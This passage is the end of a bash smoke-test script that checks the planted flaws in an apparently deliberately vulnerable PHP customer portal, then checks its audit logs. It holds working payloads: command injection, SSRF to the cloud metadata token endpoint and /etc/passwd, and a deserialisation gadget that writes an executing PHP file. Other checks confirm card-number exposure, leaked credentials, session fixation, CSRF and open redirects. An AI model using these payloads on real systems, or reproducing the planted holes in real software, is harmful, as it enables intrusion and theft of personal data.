  out=$(curl -s -H "Authorization: Bearer $HS_TOKEN" "$BASE/api/v1/me")
  contains "claims are trusted without a database check (non-existent user)" "$out" "\"customer_no\":\"$B_NO\""
  out=$(curl -s -H "Authorization: Bearer $H.$P.AAAA" -o /dev/null -w '%{http_code}' "$BASE/api/v1/me")
  equals "a wrong HS256 signature is still rejected" "$out" "401"
  out=$(curl -s -H 'Content-Type: application/json' -d "{\"username\":\"$B_USER\",\"password\":\"$B_PASS\"}" "$BASE/api/v1/auth/login")
  LEGIT=$(printf '%s' "$out" | python3 -c "import json,sys; print(json.load(sys.stdin).get('token',''))")
  if [ -n "$LEGIT" ]; then ok "API login issues a token"; else bad "API login issues a token" "$out"; fi
  out=$(curl -s -H "Authorization: Bearer $LEGIT" "$BASE/api/v1/me")
  contains "GET /me with a legitimate token" "$out" "\"username\":\"$B_USER\""
  out=$(curl -s -o /dev/null -w '%{http_code}' -H "Authorization: Bearer $LEGIT" "$BASE/api/v1/users")
  equals "customer token is refused on /users" "$out" "403"
  out=$(curl -s -o /dev/null -w '%{http_code}' "$BASE/api/v1/me")
  equals "API without a token returns 401" "$out" "401"

  say "P11 broken object level authorisation in the API"
  out=$(curl -s -H "Authorization: Bearer $LEGIT" "$BASE/api/v1/customers/$A_ID")
  contains "customer B's token reads customer A" "$out" "\"id\":$A_ID"
  local A_TAX
  A_TAX=$(psql_q "select tax_id from customers where id = $A_ID")
  contains "response includes the tax ID" "$out" "$A_TAX"
  contains "response includes the full card number" "$out" '"card_number":"4111111111111111"'
  out=$(curl -s -H "Authorization: Bearer $LEGIT" "$BASE/api/v1/customers/$A_ID/records")
  contains "records of another customer" "$out" '"records":[{'
  out=$(curl -s -H "Authorization: Bearer $LEGIT" "$BASE/api/v1/customers/$A_ID/invoices")
  contains "invoices of another customer" "$out" '"invoices":[{'
  out=$(curl -s -H "Authorization: Bearer $LEGIT" "$BASE/api/v1/invoices/$A_INVOICE")
  contains "invoice of another customer with line items" "$out" '"items":[{'

  say "P12 OS command injection"
  out=$(curl -s -b "$JADM" --data-urlencode "host=127.0.0.1; id" "$BASE/admin/tools/ping")
  contains "connectivity test runs injected commands" "$out" "uid=33(www-data)"

  say "P13 server-side request forgery"
  out=$(curl -s -b "$JADM" --data-urlencode "url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" \
        --data-urlencode "method=GET" "$BASE/admin/tools/webhook")
  contains "metadata service refuses without the header" "$out" "HTTP 403"
  out=$(curl -s -b "$JADM" --data-urlencode "url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" \
        --data-urlencode "method=GET" --data-urlencode "headers=Metadata-Flavor: Google" "$BASE/admin/tools/webhook")
  contains "custom header reaches the metadata service and the token is returned" "$out" "ya29.smoke-test-token-not-real"
  out=$(curl -s -b "$JADM" --data-urlencode "url=file:///etc/passwd" "$BASE/admin/tools/webhook")
  contains "file:// URLs are fetched too" "$out" "root:x:0:0"
  out=$(curl -s -b "$JADM" --data-urlencode "url=http://127.0.0.1/healthz" "$BASE/admin/tools/webhook")
  contains "loopback services are reachable" "$out" "&quot;status&quot;:&quot;ok&quot;"

  say "P14 unauthenticated customer export"
  out=$(curl -s -D "$WORK/export.headers" "$BASE/admin/customers/export")
  contains "export is served without a session" "$(cat "$WORK/export.headers")" "text/csv"
  contains "export contains tax IDs" "$out" "$B_TAX"
  contains "export contains full card numbers" "$out" "$B_CARD"
  equals "export has one row per customer plus a header" "$(python3 -c "import csv,sys; print(len(list(csv.reader(sys.stdin))) - 1)" <<<"$out")" "$(psql_q 'select count(*) from customers')"

  say "P15 insecure deserialisation of the prefs cookie"
  local GADGET
  GADGET=$(python3 - <<'PY'
import base64, urllib.parse
path = "/var/www/portal/public/uploads/prefs-cache.php"
body = "<?php echo 'bw-unserialize-' . (6 * 7) . ':' . shell_exec('id'); ?>"
s = 'O:13:"FragmentCache":4:{s:4:"path";s:%d:"%s";s:7:"content";s:%d:"%s";s:3:"ttl";i:120;s:5:"dirty";b:1;}' % (len(path), path, len(body), body)
print(urllib.parse.quote(base64.b64encode(s.encode()).decode(), safe=""))
PY
)
  curl -s -o /dev/null -H "Cookie: prefs=$GADGET" "$BASE/login"
  out=$(curl -s "$BASE/uploads/prefs-cache.php")
  contains "unauthenticated cookie writes a PHP file that executes" "$out" "bw-unserialize-42:uid=33(www-data)"

  say "P17 sensitive data exposure"
  out=$(curl -s -b "$JADM" "$BASE/admin/settings")
  contains "settings page shows the LDAP bind password" "$out" "Portal#2023bind"
  contains "settings page shows the SMTP password" "$out" "Mailer#2023"
  out=$(curl -s -H "Authorization: Bearer $NONE_TOKEN" "$BASE/api/v1/settings")
  contains "/api/v1/settings returns the LDAP bind password" "$out" 'Portal#2023bind'
  contains "/api/v1/settings returns the SMTP password" "$out" 'Mailer#2023'
  out=$(curl -s "$BASE/config.php.bak")
  contains "config.php.bak is served from the web root" "$out" "define('DB_PASS', '$DB_PASS')"
  out=$(curl -s -b "$JA" "$BASE/invoices?debug=1")
  contains "?debug=1 prints the SQL trace" "$out" "SQL trace"
  contains "trace includes the statements" "$out" "SELECT id, invoice_no, issued, due, status, total, paid_at FROM invoices WHERE customer_id = $A_ID"

  say "P18 session handling, CSRF and open redirect"
  curl -s -o /dev/null -D "$WORK/cookie.headers" "$BASE/login"
  out=$(grep -i '^set-cookie: PORTALSESSID' "$WORK/cookie.headers")
  contains "session cookie is issued" "$out" "PORTALSESSID="
  lacks "session cookie has no HttpOnly flag" "$(printf '%s' "$out" | tr 'A-Z' 'a-z')" "httponly"
  lacks "session cookie has no Secure flag" "$(printf '%s' "$out" | tr 'A-Z' 'a-z')" "secure"
  lacks "session cookie has no SameSite attribute" "$(printf '%s' "$out" | tr 'A-Z' 'a-z')" "samesite"
  out=$(curl -s -o /dev/null -w '%{http_code}' -H "Cookie: PORTALSESSID=fixedsessionid0000000000001" \
        --data-urlencode "username=$A_USER" --data-urlencode "password=$A_PASS" "$BASE/login")
  out=$(curl -s -o /dev/null -w '%{http_code}' -H "Cookie: PORTALSESSID=fixedsessionid0000000000001" "$BASE/dashboard")
  equals "session id chosen before sign-in stays valid afterwards (fixation)" "$out" "200"
  out=$(curl -s -L -b "$JA" -H "Origin: https://evil.example" -e "https://evil.example/csrf.html" \
        --data-urlencode "street=1 Forged Request Way" "$BASE/profile")
  equals "cross-site POST without a token changes the profile" "$(psql_q "select street from customers where id = $A_ID")" "1 Forged Request Way"
  lacks "forms carry no CSRF token" "$(curl -s -b "$JA" "$BASE/profile" | tr 'A-Z' 'a-z')" "csrf"
  out=$(curl -s -o /dev/null -w '%{redirect_url}' -G --data-urlencode "next=https://evil.example/phish" \
        --data-urlencode "x=1" -b "$JA" "$BASE/login")
  equals "open redirect for an already signed-in user" "$out" "https://evil.example/phish"
  out=$(curl -s -o /dev/null -w '%{redirect_url}' --data-urlencode "username=$A_USER" --data-urlencode "password=$A_PASS" \
        "$BASE/login?next=https%3A%2F%2Fevil.example%2Fphish")
  equals "open redirect after sign-in" "$out" "https://evil.example/phish"

  # ------------------------------------------------------------------ telemetry
  say "Audit trail and request log"
  curl -s -o /dev/null -b "$JA" -H "X-Forwarded-For: 203.0.113.77, 10.0.0.9" -H "X-Request-ID: smoke-req-0001" -A "SmokeAgent/1.0" "$BASE/invoices/view?id=$A_INVOICE"
  out=$(psql_q "select username || '|' || action || '|' || detail || '|' || ip || '|' || user_agent from audit_log where ip = '203.0.113.77' order by id desc limit 1")
  contains "audit row has username, action, detail, forwarded IP and user agent" "$out" "$A_USER|view_invoice|invoice_id=$A_INVOICE"
  contains "audit row user agent" "$out" "|203.0.113.77|SmokeAgent/1.0"
  out=$(docker exec "$WEB" grep -F 'smoke-req-0001' /var/www/portal/storage/logs/app.log | tail -1)
  if printf '%s' "$out" | python3 -c "
import json, sys
e = json.loads(sys.stdin.read())
need = ['timestamp', 'request_id', 'ip', 'user', 'method', 'path', 'status']
assert all(k in e for k in need), e
assert e['request_id'] == 'smoke-req-0001' and e['ip'] == '203.0.113.77' and e['user'] == sys.argv[1], e
assert e['method'] == 'GET' and e['path'] == '/invoices/view' and e['status'] == 200, e
" "$A_USER" 2>"$WORK/logerr"; then ok "app.log line is JSON with timestamp, request_id, ip, user, method, path, status"
  else bad "app.log line is JSON with timestamp, request_id, ip, user, method, path, status" "$(tail -1 "$WORK/logerr") :: $out"; fi
  docker exec "$WEB" cat /var/www/portal/storage/logs/app.log > "$WORK/app.log"
  if python3 -c "
import json, sys
n = 0
for line in open(sys.argv[1]):
    json.loads(line); n += 1
assert n > 100, n
print(n)
" "$WORK/app.log" >"$WORK/applog.count" 2>&1; then ok "every app.log line parses as JSON ($(cat "$WORK/applog.count") lines)"
  else bad "every app.log line parses as JSON" "$(tail -1 "$WORK/applog.count")"; fi
  for action in login login_failed logout register view_invoice pay_invoice upload_document download_document update_profile send_message \
                search export_customers admin_tools_ping admin_tools_webhook admin_backup api_login api_get_customer password_reset; do
    if [ "$(psql_q "select count(*) from audit_log where action = '$action' and created_at > now() - interval '30 minutes'")" -gt 0 ]; then
      ok "audit_log has '$action' rows from this run"
    else
      bad "audit_log has '$action' rows from this run"
    fi
  done
  out=$(psql_q "select count(*) from audit_log where action = 'export_customers' and username is null")
  if [ "$out" -gt 0 ]; then ok "unauthenticated export is recorded with no username"; else bad "unauthenticated export is recorded with no username"; fi

  say "PHP error log"
  out=$(docker exec "$WEB" sh -c 'cat /var/www/portal/storage/logs/php_errors.log 2>/dev/null | grep -v "SQL error:" | head -20')
  if [ -z "$out" ]; then ok "php_errors.log has no warnings or notices"; else bad "php_errors.log has no warnings or notices" "$out"; fi
  out=$(docker logs "$WEB" 2>&1 | grep -E 'PHP (Warning|Notice|Fatal|Parse|Deprecated)' | head -5)
  if [ -z "$out" ]; then ok "apache error log has no PHP diagnostics"; else bad "apache error log has no PHP diagnostics" "$out"; fi

  printf '\n== Result: %d passed, %d failed\n' "$PASS" "$FAIL"
  if [ "$FAIL" -gt 0 ]; then
    printf '   failed: %s\n' "${FAILED_NAMES[@]}"
    return 1
  fi
  return 0
}

case "${1:-all}" in
  up)   up ;;
  down) down ;;
  test) run_tests; exit $? ;;
  all)
    up
    run_tests
    status=$?
    if [ "${KEEP:-0}" = "1" ]; then echo "environment left running (KEEP=1): $BASE"; else down; fi
    exit $status
    ;;
  *) echo "usage: $0 [up|test|down]"; exit 2 ;;
esac
